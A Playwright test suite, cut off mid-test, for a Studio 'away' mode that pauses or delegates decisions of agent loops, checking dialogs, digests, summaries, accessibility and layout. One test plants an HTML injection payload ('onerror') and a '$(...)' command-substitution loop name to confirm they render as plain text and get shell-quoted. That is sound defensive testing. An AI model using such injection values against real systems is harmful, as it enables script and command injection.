import { mkdirSync } from "node:fs";
import { join } from "node:path";
import AxeBuilder from "@axe-core/playwright";
import { expect, test } from "@playwright/test";

const studio = "/s/dev/studio/";
const wcag = ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa", "wcag22aa"];

function today(hour, minute = 0) {
  const at = new Date();
  at.setHours(hour, minute, 0, 0);
  return at;
}

async function open(page, request, scheme, away = "none", at = today(15)) {
  await request.post(`/fixture/reset?at=${at.toISOString()}`);
  await page.clock.setFixedTime(at);
  await request.post(`/fixture/away?state=${away}`);
  await page.emulateMedia({ colorScheme: scheme, reducedMotion: "reduce" });
  await page.goto(studio);
  await expect(page.locator("[data-live-state]").first()).toHaveAttribute("data-state", "live");
}

async function noViolations(page, include) {
  let builder = new AxeBuilder({ page }).withTags(wcag);
  if (include) builder = builder.include(include);
  const results = await builder.analyze();
  expect(
    results.violations.map((v) => `${v.id}: ${v.nodes.map((n) => n.target).join(", ")}`),
  ).toEqual([]);
}

async function shoot(page, testInfo, name) {
  const file = `${testInfo.project.name}-${name}.png`;
  await page.screenshot({ path: testInfo.outputPath(file) });
  if (process.env.SCREENSHOT_DIR) {
    mkdirSync(process.env.SCREENSHOT_DIR, { recursive: true });
    await page.screenshot({ path: join(process.env.SCREENSHOT_DIR, file) });
  }
}

function slot(page, testInfo) {
  return testInfo.project.name === "phone" ? page.locator(".phone-tools") : page.locator(".side-foot");
}

for (const scheme of ["light", "dark"]) {
  test(`away: the chooser offers Quiet and Routine and starts through the core's review (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme);
    await slot(page, testInfo).locator('[data-away-open="start"]').click();
    const dialog = page.locator("#away-start");
    await expect(dialog).toBeVisible();
    await expect(dialog.locator('input[name="level"]')).toHaveCount(4);
    await expect(dialog.locator('input[value="routine"]')).toBeChecked();
    await expect(dialog.locator('input[value="routine"]')).toBeFocused();
    await expect(dialog.locator('input[value="quiet"]')).toBeEnabled();
    for (const later of ["extended", "unleashed"]) {
      await expect(dialog.locator(`input[value="${later}"]`)).toBeDisabled();
    }
    await expect(dialog.locator(".away-level.is-later .away-level-meta")).toHaveText(["Later", "Later"]);
    await expect(dialog.locator(".away-level:not(.is-later) .away-level-meta")).toHaveText(["At most 24 h", "Recommended · At most 24 h"]);
    await expect(dialog.locator(".away-lead")).toContainText("tells agents in scope with their next wake");
    await expect(dialog).not.toContainText("No agent is told");
    await expect(dialog.locator("#away-end-note")).toHaveText("Ends after 24\u00a0h");
    await expect(dialog.locator("#away-end-note")).toBeVisible();
    await expect(dialog.locator('input[name="level"][aria-describedby]')).toHaveCount(0);
    const spill = await dialog.locator(".away-level").evaluateAll((cards) =>
      cards.flatMap((card) => {
        const box = card.getBoundingClientRect();
        const edge = box.right - parseFloat(getComputedStyle(card).paddingRight) - parseFloat(getComputedStyle(card).borderRightWidth);
        return [...card.querySelectorAll("*")].filter((n) => n.getBoundingClientRect().right > edge + 0.5).map((n) => n.textContent.trim());
      }),
    );
    expect(spill, "nothing runs past a level card's edge").toEqual([]);
    await expect(dialog.locator("#away-scope")).toHaveValue("project:example-api");
    await expect(dialog.locator("#away-digest")).toHaveValue("2h");
    await expect(dialog.locator("#away-digest option")).toHaveText(["Off", "Every hour", "Every 2 hours", "Every 4 hours", "Every 8 hours"]);
    await expect(dialog.locator("#away-digest-note")).toHaveText("Counts only · at most 12");
    await expect(page.locator("#away-start-go")).toBeEnabled();
    await noViolations(page, "#away-start");
    await shoot(page, testInfo, `away-start-${scheme}`);
    await dialog.locator('input[value="quiet"]').check();
    await dialog.locator("#away-end").selectOption("120");
    await expect(dialog.locator("#away-end-note")).toBeHidden();
    await dialog.locator("#away-digest").selectOption("4h");
    const sent = page.waitForRequest((r) => r.url().endsWith("/away/prepare") && r.method() === "POST");
    await page.locator("#away-start-go").click();
    expect((await sent).postDataJSON()).toMatchObject({ action: "start", level: "quiet", scope: ["project:example-api"], forMinutes: 120, digestEvery: "4h" });
    const review = page.locator("#review");
    await expect(review).toBeVisible();
    await expect(page.locator("#review-title")).toContainText("Quiet");
    await expect(page.locator("#review-lines")).toContainText("You hand over no decisions");
    await expect(page.locator("#review-lines")).toContainText("A digest every 4 hours, at most 12, counts only.");
    await page.locator("#review-confirm").click();
    await page.waitForLoadState("load");
    await expect(slot(page, testInfo).locator(".away-indicator")).toBeVisible();
    await expect(page.locator("[data-away-line]")).toContainText("Quiet");
    await expect(page.locator("[data-away-line]")).toContainText("Example api");
    await expect(page.locator("[data-away-line]")).not.toHaveAttribute("role", /.+/);
    await expect(page.locator(".away-unnoticed")).toHaveCount(0);
    await expect(page.locator("[data-away-line]"), "a 4-hour digest falls after a 2-hour absence ends").not.toContainText("next digest");
    await noViolations(page);
    await shoot(page, testInfo, `away-on-${scheme}`);
  });

  test(`away: I'm back shows what needs you, from records (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme, "away");
    await page.locator("[data-away-line] [data-away-back]").click();
    const summary = page.locator("#away-summary");
    await expect(summary).toBeVisible();
    await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
    await expect(page.locator("#away-summary-title")).toBeFocused();
    await expect(page.locator("#away-summary-body")).not.toHaveAttribute("aria-live", /.+/);
    await expect(slot(page, testInfo).locator(".away-indicator")).toHaveCount(0);
    await expect(slot(page, testInfo).locator('[data-away-open="start"]')).toHaveCount(1);
    await expect(page.locator("[data-away-line]")).toHaveCount(0);
    await expect(summary.locator(".away-count-label")).toHaveText(["Need you", "Decisions", "Lanes", "Failed", "Checks", "Sent while away"]);
    await expect(summary.locator(".away-count.attn .away-count-value")).toHaveText("2");
    const scopeNote = summary.locator(".away-count").filter({ hasText: "Need you" }).locator("button.note");
    await scopeNote.focus();
    await page.keyboard.press("Enter");
    await expect(summary.locator(`#${await scopeNote.getAttribute("popovertarget")}`)).toBeVisible();
    await expect(summary.locator(`#${await scopeNote.getAttribute("popovertarget")}`)).toHaveText(/Only loops in this away scope/);
    await page.keyboard.press("Enter");
    await expect(summary.locator(`#${await scopeNote.getAttribute("popovertarget")}`)).toBeHidden();
    await expect(summary.locator(".away-count").filter({ hasText: "Checks" }).locator("a")).toHaveCount(0);
    await expect(summary.locator(".away-count").filter({ hasText: "Sent while away" }).locator(".away-count-value")).toHaveText("9");
    for (const href of await summary.locator(".away-count a").evaluateAll((as) => as.map((a) => a.getAttribute("href")))) {
      await expect(summary.locator(href)).toHaveCount(1);
    }
    await expect(summary.locator("#away-decided-h")).toHaveText("Decisions recorded");
    await expect(summary.locator("#away-needs .away-row-main")).toHaveText(["Example API · Coordinator", "1 approval waiting"]);
    await expect(summary.locator("#away-needs a")).toHaveText(["Open loop", "Open To review"]);
    await expect(summary.locator("#away-sends .away-row-meta")).toHaveText(["9 sent while away · 47 of 120 used"]);
    await expect(summary.locator("#away-lanes .away-row-meta")).toHaveText([/^Ended without a handoff · ended \d{2}:\d{2}$/, /^Finished · complete · finished \d{2}:\d{2}$/]);
    for (const meta of await summary.locator(".away-row-meta").allTextContents()) {
      expect(meta, "no 12-hour clock").not.toMatch(/\b(AM|PM|am|pm)\b/);
    }
    await expect(page.locator(".away-window")).toHaveText(/\d{2}:\d{2} → \d{2}:\d{2}/);
    await expect(summary.locator("#away-failed")).toContainText("Ended without a handoff");
    for (const t of await summary.locator("#away-failed .away-row-text").evaluateAll((ns) => ns.map((n) => n.innerText))) expect(t).not.toContain("no_handoff");
    for (const t of await summary.locator("#away-lanes .away-row-text").evaluateAll((ns) => ns.map((n) => n.innerText))) expect(t).not.toContain("no_handoff");
    await expect(summary.locator("#away-holds")).toContainText("Waiting for you");
    for (const t of await summary.locator("#away-holds .away-row-text").evaluateAll((ns) => ns.map((n) => n.innerText))) expect(t).not.toContain("await");
    const codeNote = summary.locator("#away-failed .away-row-meta-line button.note").first();
    await codeNote.focus();
    await page.keyboard.press("Space");
    const codePop = summary.locator(`#${await codeNote.getAttribute("popovertarget")}`);
    await expect(codePop).toBeVisible();
    await expect(codePop).toHaveText("Recorded as no_handoff. Loop name: example-api");
    await page.keyboard.press("Space");
    await expect(codePop).toBeHidden();
    await expect(summary.locator(".away-foot")).toContainText("Built from records only");
    await expect(page.locator("#away-summary-back")).toBeHidden();
    await expect(summary.locator(".away-actions")).toBeInViewport();
    await noViolations(page, "#away-summary");
    await shoot(page, testInfo, `away-back-${scheme}`);
  });

  test(`away: all clear when nothing needs you (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme, "away-clear");
    await page.locator("[data-away-line] [data-away-back]").click();
    const summary = page.locator("#away-summary");
    await expect(page.locator("#away-summary-title")).toHaveText("All clear");
    await expect(summary.locator(".away-clear")).toContainText("Nothing needs you");
    await expect(summary.locator("#away-needs")).toHaveCount(0);
    await noViolations(page, "#away-summary");
    await shoot(page, testInfo, `away-clear-${scheme}`);
    await page.keyboard.press("Escape");
    await page.waitForLoadState("load");
    await expect(slot(page, testInfo).locator('[data-away-open="start"]')).toBeVisible();
  });
}

test("away: so far while away offers I'm back, and Pause all opens its review", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away");
  await slot(page, testInfo).locator(".away-indicator").click();
  await expect(page.locator("#away-summary-title")).toHaveText("So far");
  await expect(page.locator("#away-summary-back")).toBeVisible();
  await expect(page.locator(".away-notice")).toHaveCount(0);
  await expect(page.locator("#away-needs .away-row-meta").first()).toHaveText("Held after a refusal");
  const refusedNote = page.locator("#away-needs .away-row-meta-line button.note").first();
  await refusedNote.click();
  await expect(page.locator(`#${await refusedNote.getAttribute("popovertarget")}`)).toHaveText("Recorded as refused. Loop name: example-api");
  await shoot(page, testInfo, "away-note-open");
  await refusedNote.click();
  await expect(page.locator("#away-lanes .away-row-meta")).toHaveText([/^Running · started \d{2}:\d{2}$/]);
  await expect(page.locator("[data-away-pause-all]")).toBeInViewport();
  await page.locator("[data-away-pause-all]").click();
  await expect(page.locator("#review")).toBeVisible();
  await expect(page.locator("#review-title")).toContainText("all loops");
});

test("away: a session that is not a person's cannot start it", async ({ page, request }, testInfo) => {
  await open(page, request, "light");
  await request.post("/fixture/person?value=false");
  await slot(page, testInfo).locator('[data-away-open="start"]').click();
  await expect(page.locator("#away-start-error")).toContainText("your own Studio session");
  await expect(page.locator("#away-start-go")).toBeDisabled();
});

for (const scheme of ["light", "dark"]) {
  test(`away: a start no channel took says so on the line and in the summary, refusals first (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme, "away-unnoticed");
    await expect(page.locator("[data-away-line] .away-unnoticed")).toHaveText("No channel took the start notice");
    await slot(page, testInfo).locator(".away-indicator").click();
    await expect(page.locator("#away-summary .away-notice")).toHaveText("No channel took the start notice");
    await expect(page.locator("#away-needs .away-row-meta").first()).toHaveText("Held after a refusal");
    await noViolations(page, "#away-summary");
    await shoot(page, testInfo, `away-unnoticed-${scheme}`);
  });
}

test("away: Last away fits beside access and returns focus on narrow screens", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "back");
  for (const mode of ["controls", "remote"]) {
    await request.post(`/fixture/changes?value=${mode}`);
    await page.reload();
    await expect(page.locator("body")).toHaveAttribute("data-changes", mode);
    for (const width of [320, 390, 768]) {
      await page.setViewportSize({ width, height: 844 });
      const last = page.getByRole("button", { name: "Last away" });
      await expect(last).toBeInViewport({ ratio: 1 });
      expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBe(width);
      const target = await last.boundingBox();
      expect(target.width).toBeGreaterThanOrEqual(44);
      expect(target.height).toBeGreaterThanOrEqual(44);
      const tools = page.locator(width === 768 ? ".side-foot" : ".phone-tools");
      for (const sibling of await tools.locator("button:visible:not(.away-last)").all()) {
        const box = await sibling.boundingBox();
        const apart = width === 768
          ? box.y + box.height <= target.y || target.y + target.height <= box.y
          : box.x + box.width <= target.x || target.x + target.width <= box.x;
        expect(apart).toBe(true);
      }
      if (mode === "remote" && width === 390) {
        await expect(page.locator(".phone-top .brand > span")).toHaveCSS("position", "static");
      }
      if (mode === "controls") await shoot(page, testInfo, `last-away-${width}`);
      await last.press("Enter");
      await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
      await page.keyboard.press("Escape");
      await expect(last).toBeFocused();
    }
  }
});

for (const state of ["back", "back-routine", "back-lowered", "back-extended", "back-telegram"]) {
  test(`away: Copy as text copies exactly what the summary shows (${state})`, async ({ page, request }, testInfo) => {
    await open(page, request, "light", state);
    await page.evaluate(() => {
      window.__copied = null;
      Object.defineProperty(navigator, "clipboard", { configurable: true, value: { writeText: async (t) => (window.__copied = t) } });
    });
    await slot(page, testInfo).locator('[data-away-open="summary"]').click();
    const summary = page.locator("#away-summary");
    await expect(summary.locator("#away-needs")).toBeVisible();
    await page.locator("#away-copy").click();
    await expect.poll(() => page.evaluate(() => window.__copied)).not.toBeNull();
    const copied = (await page.evaluate(() => window.__copied)).split("\n").filter((l) => l !== "");
    const shown = await summary.evaluate((dialog) => {
      const t = (n) => n.textContent.trim();
      const lines = [t(dialog.querySelector("#away-summary-title"))];
      const body = dialog.querySelector("#away-summary-body");
      for (const node of body.children) {
        if (node.matches(".away-counts")) {
          for (const c of node.querySelectorAll(".away-count")) lines.push(`${t(c.querySelector(".away-count-label"))}: ${t(c.querySelector(".away-count-value"))}`);
        } else if (node.matches("section")) {
          lines.push(t(node.querySelector("h3")));
          const hint = node.querySelector(".away-section-hint");
          if (hint) lines.push(t(hint));
          for (const row of node.querySelectorAll(".away-row-item")) {
            const main = t(row.querySelector(".away-row-main"));
            const meta = row.querySelector(".away-row-meta");
            lines.push(meta ? `${main} — ${t(meta)}` : main);
            const question = row.querySelector(".away-question");
            if (question) lines.push(t(row.querySelector(".away-question-label")), ...question.textContent.split("\n").map((l) => `| ${l}`));
            const withheld = row.querySelector(".away-question-withheld");
            if (withheld) lines.push(t(withheld));
            const command = row.querySelector(".away-command");
            if (command) lines.push(t(row.querySelector(".away-command-label")), t(command));
          }
          const how = node.querySelector(".away-answer-how");
          if (how) lines.push(t(how));
        } else {
          lines.push(t(node));
        }
      }
      return lines;
    });
    expect(copied).toEqual(shown);
    for (const section of ["Needs you", "Decisions recorded", "Failed", "Lanes", "Holds and controls", "Sends"]) {
      expect(copied).toContain(section);
    }
  });
}

test("away: records that could not be read are listed, and never read as all clear", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "clear-unread");
  const summary = page.locator("#away-summary");
  await slot(page, testInfo).locator('[data-away-open="summary"]').click();
  await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
  await expect(summary.locator(".away-unread")).toHaveText(/^Could not read: Example API · Coordinator: run log; the loop registry\. The counts may be too low\./);
  await expect(summary.locator(".away-clear")).toHaveCount(0);
  await expect(summary).not.toContainText("All clear");
  await expect(summary).not.toContainText("Nothing needs you");
  await noViolations(page, "#away-summary");
});

test("away: the page does not scroll sideways at 360 px while away or after, nor at 320 px at Routine or Extended", async ({ page, request }) => {
  for (const [state, width] of [["none", 360], ["away", 360], ["away-routine", 360], ["back", 360], ["away-routine", 320], ["away-extended", 360], ["away-extended", 320]]) {
    await page.setViewportSize({ width, height: 800 });
    await open(page, request, "light", state);
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    expect(overflow, `${state} at ${width}px`).toBeLessThanOrEqual(0);
  }
});

for (const scheme of ["light", "dark"]) {
  test(`away: So far lists the digests sent, newest first, with counts only (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme, "away");
    await expect(page.locator("[data-away-line]")).toContainText(/next digest ~\d{2}:\d{2}/);
    await slot(page, testInfo).locator(".away-indicator").click();
    const summary = page.locator("#away-summary");
    await expect(page.locator("#away-summary-title")).toHaveText("So far");
    await expect(summary.locator("#away-digests-h")).toHaveText("Digests");
    await expect(summary.locator("#away-digests .away-row-main")).toHaveText([/^Digest 2 · \d{2}:\d{2}$/, /^Digest 1 · \d{2}:\d{2}$/]);
    await expect(summary.locator("#away-digests .away-row-meta")).toHaveText(["1 need you · 1 decided · 0 failed · 2 held", "1 need you · 1 decided · 0 failed · 1 held · No channel took it"]);
    await summary.locator("#away-digests").scrollIntoViewIfNeeded();
    await noViolations(page, "#away-summary");
    await shoot(page, testInfo, `away-digests-${scheme}`);
  });
}

test("away: digests off is sent as off and the review says so", async ({ page, request }, testInfo) => {
  await open(page, request, "light");
  await slot(page, testInfo).locator('[data-away-open="start"]').click();
  await expect(page.locator("#away-start-go")).toBeEnabled();
  const rule = page.locator("#away-digest-rule");
  await expect(page.locator("#away-digest")).toHaveAttribute("aria-describedby", /away-digest-rule/);
  for (const every of ["1h", "2h", "4h", "8h"]) {
    await page.locator("#away-digest").selectOption(every);
    await expect(rule).toHaveText(
      "Ordinary notices wait for the next digest. A hold after a refusal or restriction, a hold over metered spend, a spent send limit, every loop held, or a loop finishing still pushes at once. When no digest is left before the end, notices push as they happen.",
    );
    await expect(page.locator("#away-digest-note")).toBeVisible();
  }
  await page.locator("#away-digest").selectOption("off");
  await expect(rule).toHaveText("Nothing waits. Every notice pushes as it happens.");
  await expect(page.locator("#away-digest-note")).toBeHidden();
  await noViolations(page, "#away-start");
  await page.locator("#away-remember").check();
  await page.locator("#away-start-go").click();
  await expect(page.locator("#review-lines")).toContainText("No digests while away.");
  await page.keyboard.press("Escape");
  await slot(page, testInfo).locator('[data-away-open="start"]').click();
  await expect(page.locator("#away-digest")).toHaveValue("off");
  await expect(rule).toHaveText("Nothing waits. Every notice pushes as it happens.");
});

test("away: decisions lead with the loop, and file names follow the identifiers setting", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away");
  await slot(page, testInfo).locator(".away-indicator").click();
  const decided = page.locator("#away-decided");
  await expect(decided.locator(".away-row-main")).toHaveText(["Example API · Coordinator"]);
  await expect(decided.locator(".away-row-meta")).toHaveText([/^file withheld · (\w{3} )?\d{2}:\d{2} · by loop$/]);
  await decided.getByRole("link", { name: "Show file names in Settings" }).click();
  await expect(page).toHaveURL(/\/settings#h-identifiers$/);
  await page.locator("[data-ident-toggle]").click();
  await expect(page.locator("[data-ident-toggle]")).toHaveAttribute("aria-checked", "true");
  await page.goto(studio);
  await slot(page, testInfo).locator(".away-indicator").click();
  await expect(decided.locator(".away-row-main")).toHaveText(["Example API · Coordinator"]);
  await expect(decided.locator(".away-row-meta")).toHaveText([/^decisions\/retry-budget\.md · (\w{3} )?\d{2}:\d{2} · by loop$/]);
  await expect(decided.locator(".away-section-hint")).toHaveCount(0);
});

for (const scheme of ["light", "dark"]) {
  test(`away: with no summary yet, an absence keeps its digests and I'm back (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme, "away-no-summary");
    await slot(page, testInfo).locator(".away-indicator").click();
    const summary = page.locator("#away-summary");
    await expect(page.locator("#away-summary-title")).toHaveText("So far");
    await expect(summary.locator(".away-missing p")).toHaveText("The summary is not available yet. Try again in a moment.");
    await expect(summary).not.toContainText("No absence is recorded yet");
    await expect(summary.locator(".away-window")).toContainText("now");
    await expect(summary.locator("#away-digests .away-row-item")).toHaveCount(2);
    await expect(page.locator("#away-summary-back")).toBeVisible();
    await noViolations(page, "#away-summary");
    await page.locator("#away-summary-back").click();
    await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
    await expect(summary.locator(".away-missing")).toBeVisible();
    await expect(summary.locator("#away-digests .away-row-item")).toHaveCount(2);
    await expect(page.locator("#away-summary-back")).toBeHidden();
    await noViolations(page, "#away-summary");
    await request.post("/fixture/away?state=back");
    await summary.getByRole("button", { name: "Try again" }).click();
    await expect(summary.locator("#away-needs")).toBeVisible();
    await expect(summary.locator(".away-missing")).toHaveCount(0);
  });
}

test("away: an ended absence with no summary says so, and only no absence at all says none is recorded", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "back-no-summary");
  const last = slot(page, testInfo).locator('[data-away-open="summary"]');
  await last.click();
  const summary = page.locator("#away-summary");
  await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
  await expect(summary.locator(".away-missing")).toBeVisible();
  await expect(summary.locator("#away-digests .away-row-main")).toHaveText([/^Digest 2 · /]);
  await expect(summary.locator("#away-digests")).not.toContainText("No channel took it");
  await expect(page.locator("#away-summary-back")).toBeHidden();
  for (const [state, text] of [["none", "No absence is recorded yet."], ["unreadable", "The away record could not be read, so it counts as ended."]]) {
    await request.post("/fixture/away?state=back-no-summary");
    await page.goto(studio);
    await page.route("**/api/v2/away*", async (route) => {
      await request.post(`/fixture/away?state=${state}`);
      await route.continue();
    });
    await last.click();
    await expect(page.locator("#away-summary-body")).toHaveText(text);
    await page.unroute("**/api/v2/away*");
  }
});

async function notePlacement(page, note) {
  const pop = page.locator(`#${await note.getAttribute("popovertarget")}`);
  await expect(pop).toBeVisible();
  return note.evaluate((btn) => {
    const p = document.getElementById(btn.getAttribute("popovertarget"));
    const r = p.getBoundingClientRect();
    const b = btn.getBoundingClientRect();
    const box = (x) => ({ top: x.top, bottom: x.bottom, left: x.left, right: x.right });
    const heads = [...btn.closest("dialog").querySelectorAll("h2, h3")].map((h) => ({ text: h.textContent.trim(), ...box(h.getBoundingClientRect()) }));
    return { pop: box(r), btn: box(b), heads, vw: document.documentElement.clientWidth, vh: window.innerHeight };
  });
}

function overlaps(a, b) {
  return a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom;
}

for (const width of [390, 360]) {
  for (const anchored of [true, false]) {
    test(`away: an open note sits by its button, inside the screen, over no heading, at ${width} px${anchored ? "" : " without anchor positioning"}`, async ({ page, request }, testInfo) => {
      test.skip(testInfo.project.name !== "phone", "phone widths");
      if (!anchored) {
        await page.route("**/assets/studio.css*", async (route) => {
          const res = await route.fetch();
          const css = (await res.text()).replace("@supports (position-area: block-end) and (anchor-name: --away-note)", "@supports (not-a-property: none)");
          await route.fulfill({ response: res, body: css });
        });
      }
      await page.setViewportSize({ width, height: 844 });
      await open(page, request, "light", "away");
      await slot(page, testInfo).locator(".away-indicator").click();
      await expect(page.locator("#away-summary-title")).toHaveText("So far");
      const supported = await page.evaluate(() => CSS.supports("position-area: block-end") && CSS.supports("anchor-name: --away-note"));
      expect(supported, "the browser under test supports anchor positioning").toBe(true);
      const notes = page.locator("#away-summary button.note");
      expect(await notes.count()).toBeGreaterThan(1);
      for (let i = 0; i < (await notes.count()); i++) {
        const note = notes.nth(i);
        await note.scrollIntoViewIfNeeded();
        await note.click();
        const at = await notePlacement(page, note);
        expect(at.pop.left, "inside the left edge").toBeGreaterThanOrEqual(0);
        expect(at.pop.right, "inside the right edge").toBeLessThanOrEqual(at.vw);
        expect(at.pop.top, "inside the top edge").toBeGreaterThanOrEqual(0);
        expect(at.pop.bottom, "inside the bottom edge").toBeLessThanOrEqual(at.vh);
        if (anchored) {
          const dx = Math.max(at.btn.left - at.pop.right, at.pop.left - at.btn.right, 0);
          const dy = Math.max(at.btn.top - at.pop.bottom, at.pop.top - at.btn.bottom, 0);
          expect(Math.max(dx, dy), "next to its button").toBeLessThanOrEqual(12);
          expect(overlaps(at.pop, at.btn), "not over its button").toBe(false);
          expect(at.heads.filter((h) => overlaps(at.pop, h)).map((h) => h.text), "covers no heading").toEqual([]);
        }
        if (i === 0 && anchored && width === 390) await shoot(page, testInfo, "away-note-anchored");
        await note.click();
        await expect(page.locator(`#${await note.getAttribute("popovertarget")}`)).toBeHidden();
      }
    });
  }
}

async function showIdentifiers(page) {
  await page.goto(`${studio}settings`);
  await page.locator("[data-ident-toggle]").click();
  await expect(page.locator("[data-ident-toggle]")).toHaveAttribute("aria-checked", "true");
  await page.goto(studio);
  await expect(page.locator("[data-live-state]").first()).toHaveAttribute("data-state", "live");
}

for (const scheme of ["light", "dark"]) {
  test(`away: Routine starts through the review, and its questions wait under Needs you (${scheme})`, async ({ page, request }, testInfo) => {
    await open(page, request, scheme);
    await showIdentifiers(page);
    await slot(page, testInfo).locator('[data-away-open="start"]').click();
    await expect(page.locator("#away-start-go")).toBeEnabled();
    await page.locator("#away-end").selectOption("240");
    const sent = page.waitForRequest((r) => r.url().endsWith("/away/prepare") && r.method() === "POST");
    await page.locator("#away-start-go").click();
    expect((await sent).postDataJSON()).toMatchObject({ action: "start", level: "routine", scope: ["project:example-api"], forMinutes: 240 });
    await expect(page.locator("#review-title")).toContainText("Routine");
    await expect(page.locator("#review-lines")).toContainText("the decisions the project's own rules already let the coordinator take");
    const reloaded = page.waitForEvent("load");
    await page.locator("#review-confirm").click();
    await reloaded;
    await expect(page.locator("[data-away-line]")).toContainText("Routine");
    await request.post("/fixture/away?state=away-routine");
    await page.goto(studio);
    await shoot(page, testInfo, `away-routine-on-${scheme}`);
    await page.locator("[data-away-line] [data-away-back]").click();
    const summary = page.locator("#away-summary");
    await expect(summary.locator("#away-needs .away-row-main")).toHaveText(["Example API · Coordinator", "Example API · Coordinator asks", "Example-site · Coordinator asks", "1 approval waiting"]);
    await expect(summary.locator(".away-count.attn .away-count-value")).toHaveText("4");
    await expect(summary.locator(".away-question")).toHaveText(/^Should example-api retry a failed upload 3 or 5 times\?\s+I will use 3 meanwhile/);
    await expect(summary.locator(".away-question-withheld")).toHaveText("The question's text could not be read.");
    await expect(summary.locator(".away-command")).toHaveText(["looptender reply --loop 'example-api'", "looptender reply --loop 'example-site-coordinator-2'"]);
    await expect(summary.locator(".away-answer-how")).toContainText("Looptender does not match answers to questions, so one you already answered stays listed.");
    await noViolations(page, "#away-summary");
    await summary.locator(".is-question").first().scrollIntoViewIfNeeded();
    await shoot(page, testInfo, `away-questions-${scheme}`);
  });
}

test("away: decisions taken under the absence are marked, and one after the return is not counted", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away-routine");
  await page.locator("[data-away-line] [data-away-back]").click();
  const summary = page.locator("#away-summary");
  const metas = summary.locator("#away-decided .away-row-meta");
  await expect(metas).toHaveText([/ · by loop · under aw-7f3c · after return$/, / · by lane$/, / · by loop · under aw-7f3c$/]);
  const tile = summary.locator(".away-count").filter({ hasText: "Decisions" });
  await expect(tile.locator(".away-count-value")).toHaveText("2");
  await expect(tile.locator(".note-pop")).toHaveText("1 recorded under this absence; 1 more recorded after your return, not in this count");
  await summary.locator("#away-decided").scrollIntoViewIfNeeded();
  await shoot(page, testInfo, "away-after-return");
});

test("away: a question's text needs identifiers and a person's session, and says which", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away-routine");
  await slot(page, testInfo).locator(".away-indicator").click();
  const summary = page.locator("#away-summary");
  await expect(summary.locator(".away-question-withheld")).toHaveText("The question's text is hidden while identifiers are off.");
  await expect(summary).not.toContainText("retry a failed upload");
  await summary.getByRole("link", { name: "Show question text in Settings" }).click();
  await expect(page).toHaveURL(/\/settings#h-identifiers$/);
  await showIdentifiers(page);
  await slot(page, testInfo).locator(".away-indicator").click();
  await expect(summary.locator(".away-question")).toContainText("retry a failed upload");
  await expect(summary.getByRole("link", { name: "Show question text in Settings" })).toHaveCount(0);
  await request.post("/fixture/person?value=false");
  await page.reload();
  await slot(page, testInfo).locator(".away-indicator").click();
  await expect(summary.locator(".away-question-withheld")).toHaveText("The question's text is shown only to a person's own session on this device.");
  await expect(summary.getByRole("link", { name: "Show question text in Settings" })).toHaveCount(0);
});

test("away: a question is plain text, and its command quotes the loop name", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away-routine");
  await page.evaluate(() => {
    window.__copied = null;
    Object.defineProperty(navigator, "clipboard", { configurable: true, value: { writeText: async (t) => (window.__copied = t) } });
  });
  const text = '<img src=x onerror="window.__ran=1"><b>bold</b> **stars** [link](https://example.com)';
  await page.route("**/api/v2/away*", async (route) => {
    const res = await route.fetch();
    const doc = await res.json();
    doc.summary.questions = [{ ...doc.summary.questions[0], loop: "it's $(example)", text, withheld: undefined }];
    await route.fulfill({ response: res, json: doc });
  });
  await slot(page, testInfo).locator(".away-indicator").click();
  const row = page.locator("#away-needs .is-question");
  await expect(row.locator(".away-question")).toHaveText(text);
  await expect(row.locator(".away-question *")).toHaveCount(0);
  expect(await page.evaluate(() => window.__ran)).toBeUndefined();
  const command = "looptender reply --loop 'it'\\''s $(example)'";
  await expect(row.locator(".away-command")).toHaveText(command);
  await row.getByRole("button", { name: "Copy reply command" }).click();
  await expect(row.getByRole("button", { name: "Copied" })).toBeVisible();
  await expect(row.getByRole("status")).toHaveText("Reply command copied");
  expect(await page.evaluate(() => window.__copied)).toBe(command);
});

test("away: queued questions are never read as all clear", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "away-routine");
  await page.route("**/api/v2/away*", async (route) => {
    const res = await route.fetch();
    const doc = await res.json();
    Object.assign(doc.summary, { allClear: true, ongoing: false, needsYou: [], endedAt: doc.readAt });
    await route.fulfill({ response: res, json: doc });
  });
  await slot(page, testInfo).locator(".away-indicator").click();
  await expect(page.locator("#away-needs .is-question")).toHaveCount(1);
  await expect(page.locator("#away-summary-title")).toHaveText("While you were away");
  await expect(page.locator("#away-summary .away-clear")).toHaveCount(0);
});

test("away: where only Quiet is available it is chosen, and a remembered level is used only when offered", async ({ page, request }, testInfo) => {
  await open(page, request, "light", "quiet-only");
  const start = slot(page, testInfo).locator('[data-away-open="start"]');
  const level = (name) => page.locator(`#away-start input[value="${name}"]`);
  await start.click();
  await expect(level("quiet")).toBeChecked();
  await expect(level("routine")).toBeDisabled();
  await expect(page.locator("#away-start")).not.toContainText("Recommended");
  await page.locator("#away-remember").check();
  await page.locator("#away-start-go").click();
  await expect(page.locator("#review-title")).toContainText("Quiet");
  await page.keyboard.press("Escape");
  await request.post("/fixture/away?state=none");
  await start.click();
  await expect(level("routine")).toBeEnabled();
  await expect(level("quiet"), "the remembered level").toBeChecked();
  await level("routine").check();
  await page.locator("#away-start-go").click();
  await expect(page.locator("#review-title")).toContainText("Routine");
  await page.keyboard.press("Escape");
  await request.post("/fixture/away?state=quiet-only");
  await start.click();
